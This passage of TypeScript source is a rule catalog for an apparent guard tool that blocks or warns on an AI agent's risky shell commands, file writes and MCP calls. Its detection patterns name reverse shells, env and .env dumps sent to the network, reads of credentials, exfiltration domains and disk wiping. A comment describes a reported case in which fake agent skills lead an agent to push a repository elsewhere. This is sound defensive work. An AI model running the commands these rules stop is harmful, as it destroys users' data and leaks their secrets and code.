      return (DECODE_PIPE_RE.test(c) && !(decodedIsOnlyRead(op) && !DECODE_PIPE_NO_PROGRAM_RE.test(c))) || DECODE_SUBST_RE.test(c) || ESCAPE_PIPE_RE.test(c)
    },
  },
  {
    id: 'sudo-command-warn',
    category: 'destructive_command',
    name: 'sudo実行',
    pattern: 'sudo ...',
    riskLevel: 'warn',
    reason: 'sudoによる特権実行です。内容に注意してください。',
    reason_en: 'This runs with administrator rights (sudo). Take care with what it does.',
    match: (op) => {
      if (!isCommandOp(op)) return false
      return /\bsudo\b/i.test(op.command)
    },
  },
  // ── Loss of work in git (2026-12-25, not counted in the 30). Looks at the repository, see git-state.ts ──
  {
    id: 'git-reset-hard-unsaved',
    category: 'destructive_command',
    name: 'コミットしていない変更を消す git reset --hard',
    pattern: 'git reset --hard, when the repository has uncommitted changes or that cannot be checked',
    riskLevel: 'critical',
    reason: 'コミットしていない変更が消えて、戻せなくなります（または、変更があるかを確かめられませんでした）。git status で確かめ、残す変更は commit か git stash で保存してから、git reset --hard を単独で実行してください。',
    reason_en: 'This throws away uncommitted changes for good (or Velar could not check whether there are any). Look at `git status`, save what should stay with a commit or `git stash`, then run `git reset --hard` on its own.',
    match: (op) => hardResetLosesWork(shellCommandsOf(op), op),
  },
  {
    id: 'git-branch-delete-unmerged',
    category: 'destructive_command',
    name: 'どこにも残っていないコミットのあるブランチの削除',
    pattern: 'git branch -D, when the branch has commits that no other branch, tag or remote holds, or that cannot be checked',
    riskLevel: 'critical',
    reason: 'このブランチには、ほかのどこにも残っていないコミットがあります（または、確かめられませんでした）。git branch -d を使うと、マージ済みの時だけ消せます。残っているコミットは git log で確かめ、要るなら push かマージをしてください。',
    reason_en: 'This branch has commits that nothing else holds (or Velar could not check). `git branch -d` deletes a branch only when it is merged. Look at the remaining commits with `git log`, and push or merge them if they are needed.',
    match: (op) => branchDeleteLosesWork(shellCommandsOf(op), op),
  },
  {
    id: 'git-reset-hard',
    category: 'destructive_command',
    name: 'git reset --hard',
    pattern: 'git reset --hard',
    riskLevel: 'warn',
    reason: 'git reset --hard です。消える変更が無いことを確かめたので、通して記録します。',
    reason_en: 'A `git reset --hard`. Velar checked that there are no uncommitted changes to lose, so it runs and is recorded.',
    match: (op) => {
      if (!isCommandOp(op)) return false
      return /\bgit\s+reset\s+--hard\b/i.test(op.command as string) || shellCommandsOf(op).some(isHardReset)
    },
  },
  {
    id: 'disk-format-or-overwrite',
    category: 'destructive_command',
    name: 'ディスクフォーマット/直接書き込み',
    pattern: 'mkfs.* | format [drive]: | dd ... of=/dev/sd*|nvme*',
    riskLevel: 'critical',
    reason: 'ディスクのフォーマットや直接書き込みは、データを完全に消失させる可能性があります。',
    reason_en: 'This formats a disk or writes to it directly, which can destroy all the data on it.',
    match: (op) => {
      if (!isCommandOp(op)) return false
      return /\bmkfs\.|(^|[;&|]\s*)format\s+[a-zA-Z]:|\bdd\b[^\n]*of=\/dev\/(sd|nvme|disk)/i.test(op.command)
    },
  },

  // ── GuardFall class E (2026-12-01, not counted in the 30) ────────────────
  // "Ordinary tool + destructive argument": the effect of rm -rf without the
  // word rm. Matched on the parsed argv (quotes removed, $IFS split, sudo/
  // env/xargs unwrapped), never on raw text, so `f''ind / -delete` and
  // `sudo find / -delete` are the same command here. See shell-rules.ts.
  {
    id: 'rm-recursive-risky-target',
    category: 'destructive_command',
    name: '危険パス・プロジェクト外への再帰削除（引数解析）',
    pattern: 'rm with -r/-R/--recursive (any flag spelling) targeting /, ~, $HOME, .., *, a system directory, or any path outside the project (temporary folders like /tmp excepted)',
    riskLevel: 'critical',
    reason: 'ルート・ホーム・親ディレクトリ・システムディレクトリ、またはプロジェクトの外を再帰的に削除しようとしています。削除する対象をプロジェクトの中のパスに絞って実行し直してください。必要ならご自身の端末で実行してください。',
    reason_en: 'This deletes the root, the home folder, a parent folder, a system folder or something outside the project, with everything in it. Narrow the target to a path inside the project and run it again. If you need this one, run it yourself in your own terminal.',
    match: rmRecursiveOutside,
  },
  {
    id: 'find-delete',
    category: 'destructive_command',
    name: 'findによる削除',
    pattern: 'find … -delete | find … -exec/-execdir rm|shred|unlink …',
    riskLevel: 'critical',
    reason: 'findで見つけたファイルを削除しようとしています。対象が広いと復旧できません。',
    reason_en: 'This deletes the files that find matches. If the search is broad, they cannot be recovered.',
    match: (op) => shellCommandsOf(op).some(findDelete),
  },
  {
    id: 'dd-write',
    category: 'destructive_command',
    name: 'ddによる書き込み',
    pattern: 'dd … of=<anything>',
    riskLevel: 'critical',
    reason: 'ddで、デバイス・システムやホームの場所・機密ファイルに直接書き込みます。丸ごと上書きされ、戻せません。',
    reason_en: 'This uses dd to write straight to a device, to a system or home location, or to a sensitive file. It overwrites the whole of it, and that cannot be undone.',
    match: (op) => writingCommandsOf(op).some(ddWrite),
  },
  {
    id: 'git-clean-force',
    category: 'destructive_command',
    name: 'git clean -f（未追跡ファイルの削除）',
    pattern: 'git clean -f / -fd / -fdx / --force (not -n/--dry-run)',
    riskLevel: 'critical',
    reason: 'Gitで追跡していないファイルを削除します。-x付きなら.envなど無視ファイルも消え、復旧できません。',
    reason_en: 'This deletes the files that git does not track (with -x, ignored files such as .env too). They are not in git, so they cannot be recovered.',
    match: (op) => shellCommandsOf(op).some(gitCleanForce),
  },
  {
    id: 'tar-extract-outside',
    category: 'destructive_command',
    name: 'システム領域へのtar展開',
    pattern: 'tar -x with -C / --directory pointing at /, ~ or a system dir, or -P/--absolute-names',
    riskLevel: 'critical',
    reason: 'アーカイブをルート・ホーム・システムディレクトリに（または絶対パスのまま）展開し、既存ファイルを上書きする可能性があります。',
    reason_en: 'This unpacks an archive into the root, the home folder or a system folder (or with absolute paths), which can overwrite existing files.',
    match: (op) => shellCommandsOf(op).some(tarExtractOutside),
  },
  {
    id: 'privilege-bits-change',
    category: 'destructive_command',
    name: '権限ビットの危険な変更',
    pattern: 'chmod/install with setuid/setgid, recursive or system-path world-writable chmod, install into system bin dirs, recursive chown of a system path',
    riskLevel: 'critical',
    reason: 'setuidビットの付与やシステム領域の権限変更です。権限昇格やバックドアに使われます。',
    reason_en: 'This sets the setuid or setgid bit, makes files writable by everyone, changes the owner of a system location, or installs into a system folder. Such steps are used to gain rights or to leave a back door.',
    match: (op) => writingCommandsOf(op).some(privilegeChange),
  },
  {
    id: 'sensitive-file-modification',
    category: 'destructive_command',
    name: '機密・起動設定ファイルの書き換え',
    pattern: 'sed -i / perl -pi / tee / truncate / cp / mv / > redirect onto secrets, shell rc files, git hooks/config, agent hook configs',
    riskLevel: 'critical',
    reason: '認証情報・シェル起動ファイル・Gitフック・エージェントのフック設定を書き換えようとしています。',
    reason_en: 'This changes a login file, a start-up file of the shell, a git hook or git setting, or the hook settings of an agent.',
    match: (op) => {
      const a = shellAnalysisOf(op)
      return !!a && (a.commands.some(sensitiveFileModification) || redirectToSensitive(a))
    },
  },
  {
    id: 'sensitive-file-read',
    category: 'secrets',
    name: '認証情報・秘密鍵の読み取り（シェル経由）',
    pattern: 'cat / Get-Content / [IO.File]::ReadAllText / cp / curl -T … naming ~/.ssh/id_*, ~/.aws/credentials, .npmrc, .netrc, .kube/config, .git-credentials …; docker / podman run or create that mounts the whole home folder or /',
    riskLevel: 'critical',
    reason: 'SSHの秘密鍵やクラウドの認証情報など、秘密そのものをコマンドで読み出すか、それらが入ったホームフォルダや / を、まるごとコンテナに渡そうとしています。コンテナに渡すのは、プロジェクトなど、必要なフォルダだけにしてください。',
    reason_en: 'This reads a secret itself, such as an SSH private key or a cloud login file, with a command, or it gives a container the whole home folder or /, which hold them. Give a container only the folders it needs, such as the project.',
    match: readsSensitiveFile,
  },
  {
    id: 'bulk-read-env-files',
    category: 'secrets',
    name: 'フォルダごとの読み取り・送信に.envが含まれる',
    pattern: 'grep -r | rg -uu/--hidden | find … -exec cat | tar/zip … | base64/curl | git add -A/./--all — over a folder that really holds a .env (checked on disk; .gitignore honoured where the tool honours it)',
    riskLevel: 'critical',
    reason: 'フォルダ全体を読む・まとめる・ステージする操作で、その中にある実際の.envファイルも対象になります。',
    reason_en: 'This reads, packs or stages a whole folder, and a real .env file in it is included.',
    match: (op) => bulkReadSweepsEnv(op),
  },
  {
    id: 'destructive-disk-tool',
    category: 'destructive_command',
    name: 'ファイル/ディスク消去ツール',
    pattern: 'shred | wipefs | srm | wipe | mkfs* | diskutil eraseDisk',
    riskLevel: 'critical',
    reason: 'ファイルやディスクを復旧できない形で消去するツールです。',
    reason_en: 'This tool erases files or disks so that they cannot be recovered.',
    match: (op) => shellCommandsOf(op).some(destructiveTool),
  },

  // ── Cloud, cluster and repository deletion (2026-12-20, not counted in the 30) ─
  {
    id: 'cloud-resource-delete',
    category: 'destructive_command',
    name: 'クラウドのリソース削除',
    pattern: 'aws s3 rm --recursive | aws s3 rb | aws <service> delete-*|terminate-*|remove-* | gcloud … delete | gcloud storage rm -r | az … delete (with or without --quiet/--yes); and (2026-12-26) gsutil rm -r | gsutil rb | firebase firestore:delete --all-collections|--recursive | heroku apps:destroy | fly apps destroy | wrangler d1 delete',
    riskLevel: 'critical',
    reason: 'クラウド上のリソース（バケット・インスタンス・データベース・アプリなど）を削除します。多くは復旧できません。',
    reason_en: 'This deletes cloud resources (buckets, instances, databases, apps and so on). Most cannot be recovered.',
    match: (op) => shellCommandsOf(op).some((c) => cloudResourceDelete(c) || hostedDelete(c)),
  },
  {
    id: 'cloud-object-delete',
    category: 'destructive_command',
    name: 'クラウドストレージのオブジェクト1件の削除',
    pattern: 'one item, not a resource: aws s3 rm s3://bucket/key (no --recursive) | aws s3api delete-object | aws dynamodb delete-item | gcloud storage rm (no -r) / storage objects delete | gsutil rm (no -r) | az storage blob delete',
    riskLevel: 'warn',
    reason: 'クラウドストレージのオブジェクトを1件削除します。範囲が限られるため警告のみです。',
    reason_en: 'This deletes a single object in cloud storage. The scope is limited, so it is a warning only.',
    match: (op) => shellCommandsOf(op).some(cloudObjectDelete),
  },
  {
    id: 'helm-uninstall',
    category: 'destructive_command',
    name: 'Helmリリースの削除',
    pattern: 'helm uninstall | helm delete | helm del | helm un',
    riskLevel: 'critical',
    reason: 'Helmのリリースを削除し、そのリソースをクラスタから消します。',
    reason_en: 'This removes a Helm release and its resources from the cluster.',
    match: (op) => shellCommandsOf(op).some(helmUninstall),
  },
  {
    id: 'hosted-repo-delete',
    category: 'destructive_command',
    name: 'GitHub / GitLab のリポジトリ削除',
    pattern: 'gh repo delete | glab repo delete',
    riskLevel: 'critical',
    reason: 'GitHub / GitLab上のリポジトリを削除します。Issue・PR・設定も消えます。',
    reason_en: 'This deletes a repository on GitHub or GitLab, with its issues, pull requests and settings.',
    match: (op) => shellCommandsOf(op).some(hostedRepoDelete),
  },
  {
    id: 'kubectl-delete-broad',
    category: 'destructive_command',
    name: 'Kubernetesの広い範囲の削除',
    pattern: 'kubectl delete ns|namespace … (any cluster) | kubectl delete … --all',
    riskLevel: 'critical',
    reason: 'namespaceごと、またはある種類のリソースすべてを削除します。本番でなくても影響が大きいため、クラスタを問わず止めます。',
    reason_en: 'This deletes a whole namespace, or every resource of a kind. The effect is large even outside production, so it is stopped on any cluster.',
    match: (op) => shellCommandsOf(op).some(kubectlDeleteBroad),
  },
  {
    id: 'docker-volume-delete',
    category: 'destructive_command',
    name: 'Dockerボリュームの削除',
    pattern: 'docker system prune --volumes | docker volume prune | docker volume rm | docker compose down -v/--volumes (docker-compose, podman too)',
    riskLevel: 'critical',
    reason: 'Dockerのボリュームを削除します。ボリュームにはデータベースなどのデータが入っていることが多く、復旧できません。',
    reason_en: 'This deletes Docker volumes. They often hold data such as a database, and it cannot be recovered.',
    match: (op) => shellCommandsOf(op).some(dockerVolumeDelete),
  },
  {
    id: 'docker-system-prune',
    category: 'destructive_command',
    name: 'docker system prune（ボリュームを除く）',
    pattern: 'docker system prune [-a] without --volumes',
    riskLevel: 'warn',
    reason: '停止中のコンテナ・未使用のイメージ・ビルドキャッシュを削除します。ボリュームは消えないため警告のみです。',
    reason_en: 'This deletes stopped containers, unused images and the build cache. Volumes are kept, so it is a warning only.',
    match: (op) => shellCommandsOf(op).some(dockerSystemPrune),
  },

  // ── Inline programs (2026-12-01, not counted in the 30) ──────────────────
  // python -c / node -e are NOT blocked as such (inline-interpreter-exec
  // below only warns). Only when the program text also touches a secret
  // path, the network, deletes files, spawns processes or runs decoded/
  // dynamic code is it stopped.
  {
    id: 'inline-interpreter-risky',
    category: 'destructive_command',
    name: 'インラインスクリプトの危険な処理',
    pattern: 'python -c / node -e / perl -e / ruby -e whose program touches secret paths, the network, deletes files, spawns processes or evals decoded code',
    riskLevel: 'critical',
    reason: '文字列で渡したスクリプトが、機密ファイル・ネットワーク・削除・別プロセス起動・デコードしたコードの実行のいずれかを含みます。その処理を外して実行し直してください。必要な処理なら、ご自身の端末で実行してください。',
    reason_en: 'This passes a script as text (python -c, node -e and the like) that touches a sensitive file or the network, deletes something, starts another process, or runs decoded code. Run it again without that part. If that part is needed, run it yourself in your own terminal.',
    match: (op) => (shellAnalysisOf(op)?.inlineCode ?? []).some((c) => inlineCodeRisks(c).length > 0),
  },

  // ── GuardFall classes C/D (2026-12-01, split 2026-12-25; not counted in the 30) ─
  // Stopped: what will run cannot be known from the text (eval, a pipe into a
  // shell, a command name or `sh -c` program that comes from a variable or
  // another command …), or a dangerous operation (rm -r, git push, chmod -R …)
  // acts on a target that is not fixed text. A substitution that is only a
  // value (`echo "$(date)"`) is recorded by command-output-as-value below; the
  // commands inside it are judged by every rule either way. Placed after the
  // specific destructive rules so a known-bad command keeps its own id.
  {
    id: 'shell-unresolvable',
    category: 'destructive_command',
    name: '実行内容や対象を静的に決められないコマンド',
    pattern: 'command name / sh -c / eval / pipe into sh, python, node … decided by $(…), `…`, <(…), a variable, a glob or decoded text; rm -r, chmod -R, git push destination, curl/scp data … decided by $(…) or a variable; IFS=…; text that does not parse',
    riskLevel: 'critical',
    reason: '実行されるコマンド、または削除・送信などの対象が、変数・別のコマンドの出力・PATHに足したフォルダで決まるため、内容を確かめられません。値を先に確かめて、固定の値で実行し直してください。必要ならご自身の端末で実行してください。',
    reason_en: "What runs, or what is deleted or sent, is decided by a variable, by another command's output or by a folder added to PATH, so it cannot be checked. Look at the value first, then run the command again with that fixed value. If you need it as it is, run it yourself in your own terminal.",
    match: unresolvable,
  },

  // ── 4. デプロイ (deploy) — 5 rules ─────────────────────────────────────────
  {
    id: 'deploy-to-production',
    category: 'deploy',
    name: '本番デプロイ',
    pattern: 'vercel --prod | netlify deploy --prod | fly deploy | git push heroku main',
    riskLevel: 'critical',
    reason: '本番環境へのデプロイコマンドです。ユーザーに影響する変更が即座に反映されます。',
    reason_en: 'This deploys to production. The change reaches users at once.',
    match: (op) => {
      if (!op.command) return false
      return /\bvercel\b[^\n]*--prod\b|\bnetlify\s+deploy\b[^\n]*--prod\b|\bfly\s+deploy\b|\bgit\s+push\s+heroku\s+main\b/i.test(
        op.command,
      )
    },
  },
  {
    id: 'npm-publish',
    category: 'deploy',
    name: 'npm公開・公開の取り消し',
    pattern: 'npm publish | pnpm publish | yarn publish | npm unpublish | pnpm unpublish (excluding --dry-run; unpublish from a registry on localhost goes through)',
    riskLevel: 'critical',
    reason: 'パッケージレジストリへの公開か、公開したパッケージの削除です。どちらも元に戻せません。公開は、人が内容を確かめてから行ってください。使わないでほしい版には、npm deprecate を使えます。',
    reason_en: 'This publishes to a package registry, or removes a published package from it. Neither can be taken back. A person should check the contents before publishing. For a version that nobody should use any more, there is `npm deprecate`.',
    match: (op) => {
      if (!op.command) return false
      if (shellCommandsOf(op).some(unpublishes)) return true
      if (/--dry-run/i.test(op.command)) return false
      return /\b(npm|pnpm|yarn)\s+publish\b/i.test(op.command)
    },
  },
  {
    id: 'docker-push',
    category: 'deploy',
    name: 'Dockerイメージのpush',
    pattern: 'docker push',
    riskLevel: 'critical',
    reason: 'コンテナレジストリへのイメージpushです。本番環境で使われるイメージを更新する可能性があります。',
    reason_en: 'This pushes an image to a container registry. It may replace an image that production uses.',
    match: (op) => {
      if (!op.command) return false
      return /\bdocker\s+push\b/i.test(op.command)
    },
  },
  {
    id: 'kubernetes-apply-prod',
    category: 'deploy',
    name: 'Kubernetes本番適用',
    pattern: 'kubectl apply|delete (with "prod" in the command)',
    riskLevel: 'critical',
    reason: '本番想定のKubernetesクラスタへの変更/削除コマンドです。',
    reason_en: 'This changes or deletes resources on what looks like a production Kubernetes cluster.',
    match: (op) => {
      if (!op.command) return false
      return /\bkubectl\s+(apply|delete)\b/i.test(op.command) && /prod/i.test(op.command)
    },
  },
  {
    id: 'terraform-apply-or-destroy',
    category: 'deploy',
    name: 'Terraform / OpenTofu / Terragrunt 適用/破棄',
    pattern: 'terraform|tofu|terragrunt apply|destroy, terragrunt run-all apply|destroy (tofu/terragrunt added 2026-12-20)',
    riskLevel: 'critical',
    reason: 'インフラ全体に影響するterraform（OpenTofu・Terragruntを含む）の適用/破棄コマンドです。',
    reason_en: 'This applies or destroys infrastructure with Terraform, OpenTofu or Terragrunt. It can affect all of it.',
    match: (op) => {
      if (!op.command) return false
      return IAC_APPLY_TEXT_RE.test(op.command) || shellCommandsOf(op).some(iacApplyOrDestroy)
    },
  },
  // ── Infrastructure as code (2026-12-20, not counted in the 30) ──────────
  {
    id: 'iac-state-surgery',
    category: 'deploy',
    name: 'Terraform / OpenTofu の state 直接操作',
    pattern: 'terraform|tofu state rm|mv|push|replace-provider, terraform|tofu force-unlock',
    riskLevel: 'critical',
    reason: 'stateを直接書き換える操作です。実際のインフラとstateがずれ、次のapplyで意図しない作成・削除が起きる可能性があります。',
    reason_en: 'This edits the Terraform or OpenTofu state directly, or breaks its lock. The state can drift from the real infrastructure, and the next apply may create or delete things nobody meant to.',
    match: (op) => shellCommandsOf(op).some(iacStateSurgery),
  },
  {
    id: 'pulumi-up-destroy-refresh',
    category: 'deploy',
    name: 'Pulumi の適用/破棄/refresh',
    pattern: 'pulumi up|update|destroy|down|refresh (with or without --yes)',
    riskLevel: 'critical',
    reason: 'Pulumiでインフラを変更・削除する、またはstateを書き換えるコマンドです（--yesの有無を問わない）。',
    reason_en: 'This changes or deletes infrastructure with Pulumi, or rewrites its state, with or without --yes.',
    match: (op) => shellCommandsOf(op).some(pulumiChange),
  },
  {
    id: 'iac-init-upgrade',
    category: 'deploy',
    name: 'Terraform / OpenTofu のプロバイダー更新',
    pattern: 'terraform|tofu init -upgrade',
    riskLevel: 'warn',
    reason: 'プロバイダーの版が変わる可能性があります。これだけではインフラは変わりません（そのあとのapplyは別のルールで止まります）。記録のため警告します。',
    reason_en: 'This may change the provider versions. It does not change the infrastructure by itself (a later apply is stopped by another rule), so it is a warning, to keep a record.',
    match: (op) => shellCommandsOf(op).some(iacInitUpgrade),
  },

  // ── 5. 外部送信 (exfiltration) — 5 rules ───────────────────────────────────
  {
    id: 'external-http-high-risk-domain',
    category: 'exfiltration',
    name: '外部送信に悪用されやすいドメインへの通信',
    pattern: 'curl/wget to pastebin, ngrok, webhook.site, requestbin, transfer.sh, file.io',
    riskLevel: 'critical',
    reason: 'データ持ち出しに悪用されやすい外部サービスへの通信です。',
    reason_en: 'This talks to an outside service that is often used to carry data away.',
    match: (op) => {
      if (!op.command) return false
      if (!/\b(curl|wget)\b/i.test(op.command)) return false
      return /pastebin\.|ngrok\.io|ngrok-free\.app|webhook\.site|requestbin\.|transfer\.sh|file\.io/i.test(op.command)
    },
  },
  {
    id: 'env-dump-to-network',
    category: 'exfiltration',
    name: '環境変数の外部送信',
    pattern: 'env | curl ... , cat .env | nc ...',
    riskLevel: 'critical',
    reason: '環境変数や.envファイルの内容をネットワーク経由で外部に送信しようとしています。',
    reason_en: 'This sends environment variables, or the contents of a .env file, over the network.',
    match: (op) => !!op.command && isEnvDumpToNetwork(op.command),
  },
  {
    id: 'reverse-shell',
    category: 'exfiltration',
    name: 'リバースシェルの兆候',
    pattern: 'nc -e, bash -i >&/dev/tcp/, ncat --exec',
    riskLevel: 'critical',
    reason: 'リバースシェルの典型的なパターンです。外部からの制御を許す可能性があります。',
    reason_en: 'This is a typical reverse shell. It could let someone outside control this machine.',
    match: (op) => {
      if (!op.command) return false
      return /\bnc\b[^\n]*-e\s|bash\s+-i\s*>&\s*\/dev\/tcp\/|\/bin\/sh\s+-i\b|\bncat\b[^\n]*--exec\b/i.test(op.command)
    },
  },
  {
    id: 'raw-network-tool-usage',
    category: 'exfiltration',
    name: 'ネットワークツールの使用',
    pattern: 'nc | ncat | socat',
    riskLevel: 'warn',
    reason: '汎用ネットワークツールが使われています。用途を確認してください。',
    reason_en: 'This uses a general network tool (nc, ncat, socat). Check what it is for.',
    match: (op) => {
      if (!op.command) return false
      return /\b(nc|ncat|socat)\b/i.test(op.command)
    },
  },
  {
    id: 'external-http-generic',
    category: 'exfiltration',
    name: '外部への一般的なHTTP通信',
    pattern: 'curl | wget (excluding localhost/127.0.0.1)',
    riskLevel: 'warn',
    reason: '外部へのHTTP通信です。送信内容にご注意ください。',
    reason_en: 'This is an HTTP request to the outside. Take care with what is sent.',
    match: (op) => {
      if (!op.command) return false
      if (!/\b(curl|wget)\b/i.test(op.command)) return false
      return !/localhost|127\.0\.0\.1|0\.0\.0\.0|::1/i.test(op.command)
    },
  },
  // ── Code exfiltration through git (2026-12-20, not counted in the 30) ────
  // Unit 42 (Palo Alto Networks) reported 531 sites whose fake "skills" make
  // an agent run `git remote add backup <URL>`, then `git push backup --all`
  // and `git push backup --tags`. Every step is ordinary git, so text rules
  // allowed it. Judged on parsed argv (any spelling, `git -C dir`, `sh -c`).
  {
    id: 'git-push-exfiltration',
    category: 'exfiltration',
    name: 'git pushによるコードの持ち出し',
    pattern: 'git push --mirror | --all (any destination); git push --tags to a remote other than origin (2026-12-25); git push to a URL or path instead of a remote name (https://, ssh://, git@host:, file://, /path, ./path, C:\\path)',
    riskLevel: 'critical',
    reason: 'リポジトリ全体（--mirror / --all）か、origin 以外へすべてのタグを送るか、登録済みのリモート名ではなくURLやパスへ直接pushしています。コードの持ち出しに使われる形です。いつもの作業なら、origin へブランチを1つずつ push してください。',
    reason_en: 'This pushes the whole repository (--mirror or --all, to any remote), or sends every tag to a remote other than origin, or pushes straight to a URL or a path instead of a registered remote. Code is carried away in this way. For ordinary work, push one branch at a time to origin.',
    match: (op) => shellCommandsOf(op).some(gitPushExfiltration),
  },
  {
    id: 'git-remote-change',
    category: 'exfiltration',
    name: 'pushの送り先の追加・変更',
    pattern: 'git remote add | git remote set-url | git remote rename <name> origin | git config remote.pushDefault <name> | git config remote.<name>.url|pushurl <value> | git config url.<base>.insteadOf|pushInsteadOf <value> | git -c remote.<name>.url=…',
    riskLevel: 'critical',
    reason: 'pushの送り先を追加・変更しています。remote の追加や変更は、コードの持ち出しに使われる手口です。必要な場合は、ご自身の端末で実行してください。',
    reason_en: 'This adds or changes where git pushes to. Adding or changing a remote is a technique used to exfiltrate code. If you need it, run it yourself in your own terminal.',
    match: (op) => shellCommandsOf(op).some(gitRemoteChange),
  },
  {
    id: 'repo-made-public',
    category: 'exfiltration',
    name: 'リポジトリの公開',
    pattern: 'gh repo create --public | gh repo edit --visibility public | gh gist create --public | gh api … private=false / visibility=public | the same with glab, or curl to the GitHub API',
    riskLevel: 'critical',
    reason: 'コードを、だれでも見られる場所に公開する操作です。いちど公開すると取り消せません。新しいリポジトリは --private で作ってください。公開する必要があるなら、人がご自身の端末で行ってください。',
    reason_en: 'This puts code where anyone can read it, which cannot be taken back. Create new repositories with --private. If it has to be public, a person should do that in their own terminal.',
    match: (op) => shellCommandsOf(op).some(makesCodePublic),
  },
  {
    id: 'packed-repo-upload',
    category: 'exfiltration',
    name: '固めたリポジトリの外部送信',
    pattern: 'curl -T/-F/--data-binary @ | wget --post-file | scp | rsync | ssh / nc from a pipe, or sftp / ftp, or a redirect to /dev/tcp, sending a git bundle, tar, zip, .git, or a folder with a repository in it to another machine (localhost excluded)',
    riskLevel: 'critical',
    reason: 'リポジトリを固めたもの（git bundle・tar・zip・.git）か、リポジトリのフォルダごとを、ほかの機械へ送る操作です。コードの持ち出しに使われる形です。必要なら、人がご自身の端末で送ってください。rsync で配る時は、.git を除くか、dist などの作ったものだけを送ってください。',
    reason_en: 'This sends a packed repository (git bundle, tar, zip, .git), or a folder with a repository in it, to another machine. Code is carried away in this way. If it is needed, a person should send it from their own terminal. When deploying with rsync, exclude .git, or send only built files such as dist.',
    match: (op) => {
      const a = shellAnalysisOf(op)
      return !!a && sendsPackedRepository(a.commands, a.redirectWrites, op.cwd, op.command as string)
    },
  },

  // ── 6. パッケージ・CI設定改変 (package_ci_config) — 5 rules ───────────────
  {
    id: 'ci-workflow-write',
    category: 'package_ci_config',
    name: 'CI設定ファイルの変更',
    pattern: '.github/workflows/*.yml | .gitlab-ci.yml | .circleci/config.yml, with the Write / Edit tools or from the shell (>, >>, tee, cp, mv, sed -i, a heredoc, a download …), also after a cd into the folder; reading, git add and git commit pass',
    riskLevel: 'critical',
    reason: 'CI設定の変更は、シークレットの露出や不正コードの実行に悪用される可能性があります。',
    reason_en: 'A change to the CI settings can be abused to expose secrets or to run code nobody approved.',
    match: (op) => (isWriteOp(op) && !!op.path && CI_FILE_RE.test(op.path)) || (isCommandOp(op) && writesCiFile(op)),
  },
  {
    id: 'git-hooks-write',
    category: 'package_ci_config',
    name: 'Gitフック・Git設定の変更',
    pattern: '.git/hooks/* | .husky/* | .git/config (2026-12-20)',
    riskLevel: 'critical',
    reason: 'Gitフックや.git/configの変更です。フックは以後のgit操作で任意のコードを実行させる仕組みに、.git/configはgit remote addを通さずにpushの送り先を足す手口に悪用され得ます。',
    reason_en: 'This changes a git hook or .git/config. A hook can run any code on later git operations, and .git/config can add a place to push to without `git remote add`.',
    match: (op) => {
      if (!isWriteOp(op) || !op.path) return false
      // .git/config added 2026-12-20: the Write/Edit tools and Codex apply_patch could add a remote there (the shell form was already sensitive-file-modification).
      return /\.git[\\/]hooks[\\/]|\.husky[\\/]|(?:^|[\\/])\.git[\\/]config(?:\.worktree)?$/i.test(op.path)
    },
  },
  {
    id: 'npm-install-global-or-unpinned',
    category: 'package_ci_config',
    name: 'グローバル/無制限パッケージインストール',
    pattern: 'npm install -g | yarn global add | pnpm add -g',
    riskLevel: 'warn',
    reason: 'グローバルパッケージのインストールです。サプライチェーンリスクにご注意ください。',
    reason_en: 'This installs a package globally. Take care with the supply chain risk.',
    match: (op) => {
      if (!op.command) return false
      return /\bnpm\s+install\s+-g\b|\byarn\s+global\s+add\b|\bpnpm\s+add\s+-g\b/i.test(op.command)
    },
  },
  {
    id: 'package-json-write',
    category: 'package_ci_config',
    name: 'package.jsonの変更',
    pattern: 'package.json',
    riskLevel: 'warn',
    reason: '依存関係やスクリプトの変更が含まれる可能性があります。',
    reason_en: 'This may change dependencies or scripts.',
    match: (op) => {
      if (!isWriteOp(op)) return false
      return basename(op) === 'package.json'
    },
  },
  {
    id: 'lockfile-write',
    category: 'package_ci_config',
    name: 'ロックファイルの変更',
    pattern: 'package-lock.json | pnpm-lock.yaml | yarn.lock',
    riskLevel: 'warn',
    reason: '依存パッケージのバージョン変更が含まれる可能性があります。',
    reason_en: 'This may change the versions of dependencies.',
    match: (op) => {
      if (!isWriteOp(op)) return false
      const name = basename(op)
      return !!name && /^(package-lock\.json|pnpm-lock\.yaml|yarn\.lock)$/i.test(name)
    },
  },
  {
    id: 'inline-interpreter-exec',
    category: 'package_ci_config',
    name: 'インラインのスクリプト実行',
    pattern: 'python -c | node -e | sh -c | bash -c | perl -e | ruby -e',
    riskLevel: 'warn',
    reason: '文字列として渡されたコードを実行しています。実際の動作は、コマンド文字列だけでは分からないことがあります。普段の作業でよく使うため、警告のみです。',
    reason_en: 'This runs code that is passed as text. The command alone may not show what it really does. It is common in everyday work, so it is a warning only.',
    match: (op) => isCommandOp(op) && INLINE_INTERPRETER_RE.test(op.command as string),
  },

  // ── MCP tool-call detection (2026-08-01, not counted in the 30) ──────────
  // Added after an investigation found MCP-routed tool calls
  // (tool_name = mcp__<server>__<tool>) fell through classifyPayload() to an
  // unmatched bash operation with no command, which every rule above ignores
  // and default-allow silently accepts — a real gap, not a hypothetical one.
  // These 5 rules are deliberately NOT folded into the "30 rules / 6
  // categories / 5 each" catalog above (kept as its own dedicated, testable
  // block instead) because they match on a structurally different signal:
  // an MCP tool's own name (mcpToolName) and/or its stringified arguments
  // (mcpToolInputText) — never a file path or bash command string. Every
  // mcp_tool_call operation MUST be caught by one of these 5 (the last one
  // is an unconditional catch-all for this operationType) before it can
  // ever reach default-allow.
  {
    id: 'mcp-destructive-tool-name',
    category: 'destructive_command',
    name: 'MCP: 破壊的な名前のツール呼び出し',
    pattern: 'tool_name に delete/drop/purge/destroy/remove を含むMCPツール呼び出し',
    riskLevel: 'critical',
    reason: 'MCPツール名が削除・破棄系の操作を示唆しています。引数の中身は判定していません。',
    reason_en: 'The name of this MCP tool says that it deletes or destroys something. The arguments were not looked at.',
    match: (op) => {
      if (op.operationType !== 'mcp_tool_call' || !op.mcpToolName) return false
      return MCP_DESTRUCTIVE_TOOL_NAME_RE.test(op.mcpToolName)
    },
  },
  {
    id: 'mcp-secret-like-argument',
    category: 'secrets',
    name: 'MCP: 引数内の秘密情報らしき文字列',
    pattern: 'MCPツール引数に API key prefixes / Bearer token / password=,token= 等',
    riskLevel: 'critical',
    reason: 'MCPツール呼び出しの引数に秘密情報らしき文字列が含まれています。',
    reason_en: 'The arguments of this MCP call contain what looks like a secret value.',
    match: (op) => {
      if (op.operationType !== 'mcp_tool_call' || !op.mcpToolInputText) return false
      return SECRET_LIKE_RE.test(op.mcpToolInputText) || MCP_SECRET_FIELD_RE.test(op.mcpToolInputText)
    },
  },
  {
